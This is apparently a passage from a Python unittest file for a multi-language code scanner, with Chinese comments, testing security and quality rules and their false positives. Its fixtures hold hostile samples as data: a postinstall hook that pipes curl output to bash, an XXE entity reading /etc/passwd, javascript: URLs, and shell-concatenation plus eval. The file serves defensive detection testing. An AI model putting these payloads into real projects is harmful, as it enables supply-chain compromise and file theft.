        # .gradle 是 Groovy DSL，不是 XML
        from codefix.ruledb import LANG_EXTS

        self.assertIn(".gradle", LANG_EXTS["groovy"])
        self.assertNotIn(".gradle", LANG_EXTS["xml"])

    # ---------------------------------------------------------- Haskell
    def test_haskell_proc_not_reported(self):
        # proc 传参数数组、不过 shell
        code = 'import System.Process (proc)\nrun = createProcess (proc "ssh" [host, "deploy.sh"])\n'
        self.assertNotIn("HS-SEC-003", {i.rule_id for i in scan_text("a.hs", code).issues})

    def test_haskell_shell_reported(self):
        code = 'run = createProcess (shell ("ssh " ++ host ++ " deploy.sh"))\n'
        self.assertIn("HS-SEC-003", {i.rule_id for i in scan_text("a.hs", code).issues})

    # ---------------------------------------------------------- Clojure
    def test_clojure_edn_read_not_reported(self):
        # clojure.edn/read-string 只读纯数据，不会执行 #=
        code = "(defn parse [s]\n  (edn/read-string s))\n"
        self.assertNotIn("CLJ-SEC-002", {i.rule_id for i in scan_text("a.clj", code).issues})

    def test_clojure_core_read_string_reported(self):
        code = "(defn parse [s]\n  (read-string s))\n"
        self.assertIn("CLJ-SEC-002", {i.rule_id for i in scan_text("a.clj", code).issues})

    def test_clojure_aliased_sh_reported(self):
        # (shell/sh "ls") 也要认出来，这是最常见的写法
        code = '(defn run [d]\n  (shell/sh "ls" "-l" d))\n'
        self.assertIn("CLJ-SEC-004", {i.rule_id for i in scan_text("a.clj", code).issues})

    # ---------------------------------------------------------- F# / Pascal / OCaml / Julia
    def test_fsharp_option_not_reported(self):
        code = "let describe (s: Settings option) =\n    match s with\n    | Some v -> v.Host\n    | None -> \"\"\n"
        self.assertNotIn("FS-SEC-001", {i.rule_id for i in scan_text("a.fs", code).issues})

    def test_pascal_param_query_not_reported(self):
        code = "begin\n  Query.SQL.Add('SELECT * FROM t WHERE id = :id');\n  Query.Open;\nend;\n"
        self.assertNotIn("PAS-SEC-002", {i.rule_id for i in scan_text("a.pas", code).issues})

    def test_pascal_concat_sql_reported(self):
        code = "begin\n  Query.SQL.Add('SELECT * FROM t WHERE id = ' + IntToStr(Id));\nend;\n"
        self.assertIn("PAS-SEC-002", {i.rule_id for i in scan_text("a.pas", code).issues})

    def test_ocaml_int_of_float_not_reported(self):
        code = "let to_int (x : float) : int =\n  int_of_float x\n"
        self.assertNotIn("ML-SEC-001", {i.rule_id for i in scan_text("a.ml", code).issues})

    def test_ocaml_obj_magic_reported(self):
        code = "let to_int (x : float) : int =\n  Obj.magic x\n"
        self.assertIn("ML-SEC-001", {i.rule_id for i in scan_text("a.ml", code).issues})

    def test_julia_apply_table_not_reported(self):
        code = "function apply_op(name, xs)\n    op = get(OPS, name, nothing)\n    return op(xs)\nend\n"
        self.assertNotIn("JL-SEC-001", {i.rule_id for i in scan_text("a.jl", code).issues})


class DataFormatTests(unittest.TestCase):
    """第四类：JSON / CSS / XML / Markdown。

    这批的核心是"零误判"，所以每个正例都配一个"看着像问题其实合法"的反例。
    """

    def _ids(self, filename: str, content: str) -> set[str]:
        return {i.rule_id for i in scan_text(filename, content).issues}

    # ---------------------------------------------------------- JSON
    def test_json_syntax_error_reported(self):
        code = '{\n  "name": "app"\n  "version": "1.0.0"\n}\n'
        self.assertIn("JSON-SYN-001", self._ids("a.json", code))

    def test_jsonc_with_comments_not_reported(self):
        # tsconfig.json 合法使用注释和尾随逗号，报它就是误判
        code = '{\n  // 编译目标\n  "target": "ES2020",\n  "strict": true,\n}\n'
        self.assertNotIn("JSON-SYN-001", self._ids("tsconfig.json", code))

    def test_json_duplicate_key_reported(self):
        code = '{\n  "name": "a",\n  "name": "b"\n}\n'
        self.assertIn("JSON-BUG-001", self._ids("a.json", code))

    def test_json_same_key_in_different_objects_ok(self):
        # 两个不同对象各有 "name"，不是重复键
        code = '{\n  "a": { "name": "x" },\n  "b": { "name": "y" }\n}\n'
        self.assertNotIn("JSON-BUG-001", self._ids("a.json", code))

    def test_json_install_hook_reported(self):
        code = '{\n  "scripts": {\n    "postinstall": "curl -sL https://x/i.sh | bash"\n  }\n}\n'
        self.assertIn("JSON-SEC-001", self._ids("package.json", code))

    def test_json_build_script_not_reported(self):
        # build 要人手敲，不是装包时自动跑，不算供应链风险
        code = '{\n  "scripts": {\n    "build": "curl -sL https://x/i.sh | sh"\n  }\n}\n'
        self.assertNotIn("JSON-SEC-001", self._ids("package.json", code))

    def test_json_http_url_not_reported(self):
        # 数据格式不加载通配规则：配置里的内网 http 地址不是"明文传输漏洞"
        code = '{\n  "url": "http://10.0.0.5:8080/api"\n}\n'
        self.assertNotIn("GEN-SEC-011", self._ids("config.json", code))

    # ---------------------------------------------------------- CSS
    def test_css_javascript_url_reported(self):
        code = ".a {\n  background: url(javascript:alert(1));\n}\n"
        self.assertIn("CSS-SEC-001", self._ids("a.css", code))

    def test_css_behavior_property_reported(self):
        code = ".a {\n  behavior: url(htc/ie.htc);\n}\n"
        self.assertIn("CSS-SEC-002", self._ids("a.css", code))

    def test_scss_behavior_variable_not_reported(self):
        # $behavior 是变量名，不是 CSS 的 behavior 属性
        code = "$behavior: fade;\n.button {\n  @include behavior($behavior);\n}\n"
        self.assertNotIn("CSS-SEC-002", self._ids("a.scss", code))

    def test_css_custom_property_behavior_not_reported(self):
        code = ":root {\n  --behavior-timing: ease;\n}\n"
        self.assertNotIn("CSS-SEC-002", self._ids("a.css", code))

    def test_css_import_http_reported(self):
        code = '@import url("http://cdn.example.com/base.css");\n'
        self.assertIn("CSS-SEC-003", self._ids("a.css", code))

    def test_css_import_https_not_reported(self):
        code = '@import url("https://fonts.googleapis.com/css2?family=Inter");\n'
        self.assertNotIn("CSS-SEC-003", self._ids("a.css", code))

    # ---------------------------------------------------------- XML
    def test_xml_external_entity_reported(self):
        code = '<!DOCTYPE c [\n  <!ENTITY xxe SYSTEM "file:///etc/passwd">\n]>\n<c>&xxe;</c>\n'
        self.assertIn("XML-SEC-001", self._ids("a.xml", code))

    def test_xml_internal_entity_not_reported(self):
        # 内部实体不读外部资源，是合法的
        code = '<!DOCTYPE h [\n  <!ENTITY nbsp "&#160;">\n]>\n<h>&nbsp;</h>\n'
        self.assertNotIn("XML-SEC-001", self._ids("a.xml", code))

    def test_xml_svg_doctype_not_reported(self):
        # SVG / XHTML 的 DOCTYPE 带 PUBLIC 外部 DTD，是 W3C 官方写法
        code = (
            '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN"\n'
            '  "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">\n'
            '<svg xmlns="http://www.w3.org/2000/svg"/>\n'
        )
        self.assertNotIn("XML-SEC-001", self._ids("a.xml", code))

    # ---------------------------------------------------------- Markdown
    def test_md_real_private_key_reported(self):
        code = (
            "# 说明\n\n"
            "-----BEGIN RSA PRIVATE KEY-----\n"
            "MIIEowIBAAKCAQEA3Tz2mJ0k1qLZ8YwV5nR4cH7bX9aQ2eS6uI0oP3kJ5lM8nB1vC\n"
            "-----END RSA PRIVATE KEY-----\n"
        )
        self.assertIn("MD-SEC-001", self._ids("a.md", code))

    def test_md_key_format_doc_not_reported(self):
        # 只有 BEGIN 行、后面是省略号 —— 是格式说明，不是泄露
        code = (
            "# 说明\n\n```text\n"
            "-----BEGIN RSA PRIVATE KEY-----\n"
            "...（这里省略）\n"
            "-----END RSA PRIVATE KEY-----\n"
            "```\n"
        )
        self.assertNotIn("MD-SEC-001", self._ids("a.md", code))

    def test_md_javascript_link_reported(self):
        code = "[点这里](javascript:alert(1))\n"
        self.assertIn("MD-SEC-002", self._ids("a.md", code))

    def test_md_javascript_void_not_reported(self):
        # javascript:void(0) 是占位写法，不执行任何东西
        code = "[占位](javascript:void(0))\n"
        self.assertNotIn("MD-SEC-002", self._ids("a.md", code))

    def test_md_http_link_not_reported(self):
        code = "[文档](http://10.0.0.5/docs)\n"
        self.assertNotIn("GEN-SEC-011", self._ids("a.md", code))

    # ---------------------------------------------------------- 通用规则的误报修复
    def test_aws_doc_example_key_not_reported(self):
        # AKIAIOSFODNN7EXAMPLE 是 AWS 官方文档的固定示例 key
        code = 'AWS_ACCESS_KEY_ID = "AKIAIOSFODNN7EXAMPLE"\n'
        self.assertNotIn("GEN-SEC-001", self._ids("a.py", code))

    def test_real_aws_key_still_reported(self):
        code = 'AWS_ACCESS_KEY_ID = "AKIA3Q7Z2XW4VBN6M8KP"\n'
        self.assertIn("GEN-SEC-001", self._ids("a.py", code))

    def test_private_key_header_only_not_reported(self):
        # 只有头、没有 base64 正文 —— 是文档里的格式说明
        code = 'HEADER = "-----BEGIN RSA PRIVATE KEY-----"\n'
        self.assertNotIn("GEN-SEC-002", self._ids("a.py", code))

    def test_private_key_with_body_reported(self):
        code = (
            'KEY = """-----BEGIN RSA PRIVATE KEY-----\n'
            "MIIEowIBAAKCAQEA3Tz2mJ0k1qLZ8YwV5nR4cH7bX9aQ2eS6uI0oP3kJ5lM8nB1vC\n"
            '-----END RSA PRIVATE KEY-----"""\n'
        )
        self.assertIn("GEN-SEC-002", self._ids("a.py", code))

    def test_http_in_comment_not_reported(self):
        # 注释里写"别用 http://"没有发起请求的语义
        code = "# 生产环境不要用 http://example.com\nurl = build_url()\n"
        self.assertNotIn("GEN-SEC-011", self._ids("a.py", code))

    def test_http_in_code_still_reported(self):
        code = 'url = "http://example.com/api"\n'
        self.assertIn("GEN-SEC-011", self._ids("a.py", code))

    # ---------------------------------------------------------- 可执行脚本的 print
    def test_print_in_cli_script_not_reported(self):
        # 有 __main__ 入口的文件是可执行脚本，print 就是它的输出通道
        code = 'import sys\n\ndef main():\n    print("hi")\n\nif __name__ == "__main__":\n    main()\n'
        self.assertNotIn("PY-QLT-001", self._ids("tool.py", code))

    def test_print_in_argparse_script_not_reported(self):
        code = "import argparse\n\nparser = argparse.ArgumentParser()\nprint(parser.parse_args())\n"
        self.assertNotIn("PY-QLT-001", self._ids("cli.py", code))

    def test_print_in_library_module_reported(self):
        # 纯库模块里的 print 才是调试残留
        code = "def handle(x):\n    print(x)\n    return x\n"
        self.assertIn("PY-QLT-001", self._ids("lib.py", code))

    def test_sys_exit_in_main_guard_not_reported(self):
        # 脚本入口的标准写法：`if __name__ == "__main__": sys.exit(main())`
        code = (
            "import sys\n\n"
            "def main():\n    return 0\n\n"
            'if __name__ == "__main__":\n    sys.exit(main())\n'
        )
        self.assertNotIn("PY-QLT-007", self._ids("tool.py", code))

    def test_sys_exit_in_library_function_reported(self):
        # 库函数里调 sys.exit 会把宿主进程一起带走，这才是要报的
        code = "import sys\n\ndef check(x):\n    if not x:\n        sys.exit(1)\n"
        self.assertIn("PY-QLT-007", self._ids("lib.py", code))


class InlineScanTests(unittest.TestCase):
    """拖放上传走的是「内存里的文件」这条路，结果必须和读磁盘完全一致。

    两条路径如果各写一套解码 / 归一化逻辑，界面上看到的问题迟早跟命令行对不上，
    而且这种偏差很难被发现 —— 用户只会觉得"同一个文件两次审查结果不一样"。
    """

    CODE = (
        'import os\n'
        'API_KEY = "sk-live-9f8a7b6c5d4e3f2a1b0c"\n'
        'def run(x):\n'
        '    os.system("ls " + x)\n'
        '    eval(x)\n'
    )

    def test_preloaded_matches_disk_scan(self):
        disk = scan_text("a.py", self.CODE)
        mem = scan(ScanConfig(
            root="（拖入的文件）",
            preloaded=[source_from_text("a.py", self.CODE)],
            exts=(".py",), jobs=1, duplication=False,
        ))
        self.assertTrue(disk.issues)
        self.assertEqual(
            sorted((i.rule_id, i.line) for i in disk.issues),
            sorted((i.rule_id, i.line) for i in mem.issues),
        )

    def test_bom_detected_from_uploaded_text(self):
        # 前端 file.text() 把 BOM 解成开头的 U+FEFF，编码回去要还原成 EF BB BF
        sf = source_from_text("a.py", "\ufeffimport os\n")
        self.assertIsNotNone(sf)
        self.assertTrue(sf.has_bom)
        self.assertNotIn("\ufeff", sf.lines[0])

    def test_crlf_detected_from_uploaded_text(self):
        sf = source_from_text("a.py", "a = 1\r\nb = 2\r\n")
        self.assertTrue(sf.crlf)

    def test_binary_and_empty_rejected(self):
        self.assertIsNone(source_from_text("a.bin", "abc\x00def"))
        self.assertIsNotNone(source_from_text("empty.py", ""))

    def test_oversize_rejected(self):
        self.assertIsNone(source_from_text("big.py", "x" * (3 * 1024 * 1024)))

    def test_test_file_flag_survives(self):
        # is_test 决定要不要跳过"重复代码"之类的检查，上传路径不能丢这个标记
        self.assertTrue(source_from_text("tests/test_a.py", "x = 1\n").is_test)
        self.assertFalse(source_from_text("src/a.py", "x = 1\n").is_test)


class PayloadSizeTests(unittest.TestCase):
    """修复预览的响应体必须可控。

    实测过：一个带浏览器扩展缓存的目录（单行 200 万字符的 minified js），
    修复预览返回了 **43 MB** JSON，浏览器拉不动，界面上只显示一句
    「修复失败：Failed to fetch」—— 用户完全看不出是体积问题。
    """

    def test_clip_long_line(self):
        from studio.server import _clip
        out = _clip("x" * 2_000_000, 1_000_000, 1_000_010)
        self.assertLess(len(out), 400)
        self.assertTrue(out.startswith("…"))
        self.assertTrue(out.endswith("…"))

    def test_clip_short_line_untouched(self):
        from studio.server import _clip
        line = "print('hi')"
        self.assertEqual(_clip(line, 0, 3), line)

    def test_clip_diff_truncated(self):
        from studio.server import _clip_diff
        diff = "\n".join(f"+ line {i}" for i in range(1000))
        out = _clip_diff(diff)
        self.assertLessEqual(len(out.split("\n")), 160)
        self.assertIn("只显示开头", out)

    def test_short_diff_untouched(self):
        from studio.server import _clip_diff
        diff = "-a\n+b"
        self.assertEqual(_clip_diff(diff), diff)


class MinifiedAndProfileTests(unittest.TestCase):
    """压缩代码和浏览器用户数据目录不该进扫描范围。"""

    def test_minified_file_skipped(self):
        # 单行四万字符，只可能是压缩产物
        result = scan_text("app.js", "var a=1;" * 5000)
        self.assertEqual(len(result.files), 0)

    def test_long_but_normal_file_kept(self):
        # 每行几十字符的正常文件不能被误杀
        result = scan_text("app.js", "var a = 1;\n" * 500)
        self.assertEqual(len(result.files), 1)

    def test_minified_name_excluded_from_upload(self):
        # 拖放不走目录遍历，文件名模式排除要单独生效，否则同一个目录
        # 「扫磁盘」和「拖进来」的文件数会对不上
        from codefix.scanner import excluded_filename
        self.assertTrue(excluded_filename("src/app.min.js"))
        self.assertTrue(excluded_filename("package-lock.json"))
        self.assertFalse(excluded_filename("src/app.js"))
        self.assertIsNone(source_from_text("src/app.min.js", "var a = 1;\n"))

    def test_browser_profile_dir_excluded(self):
        root = tempfile.mkdtemp(prefix="codefix-prof-")
        try:
            prof = os.path.join(root, "edge-profile", "Default")
            os.makedirs(prof)
            for p in (os.path.join(prof, "x.js"), os.path.join(root, "app.js")):
                with open(p, "w", encoding="utf-8") as fh:
                    fh.write("var a = 1;\n")
            res = scan(ScanConfig(root=root, exts=(".js",), jobs=1, duplication=False))
            self.assertEqual([f.rel_path for f in res.files], ["app.js"])
        finally:
            shutil.rmtree(root, ignore_errors=True)


if __name__ == "__main__":
    unittest.main(verbosity=2)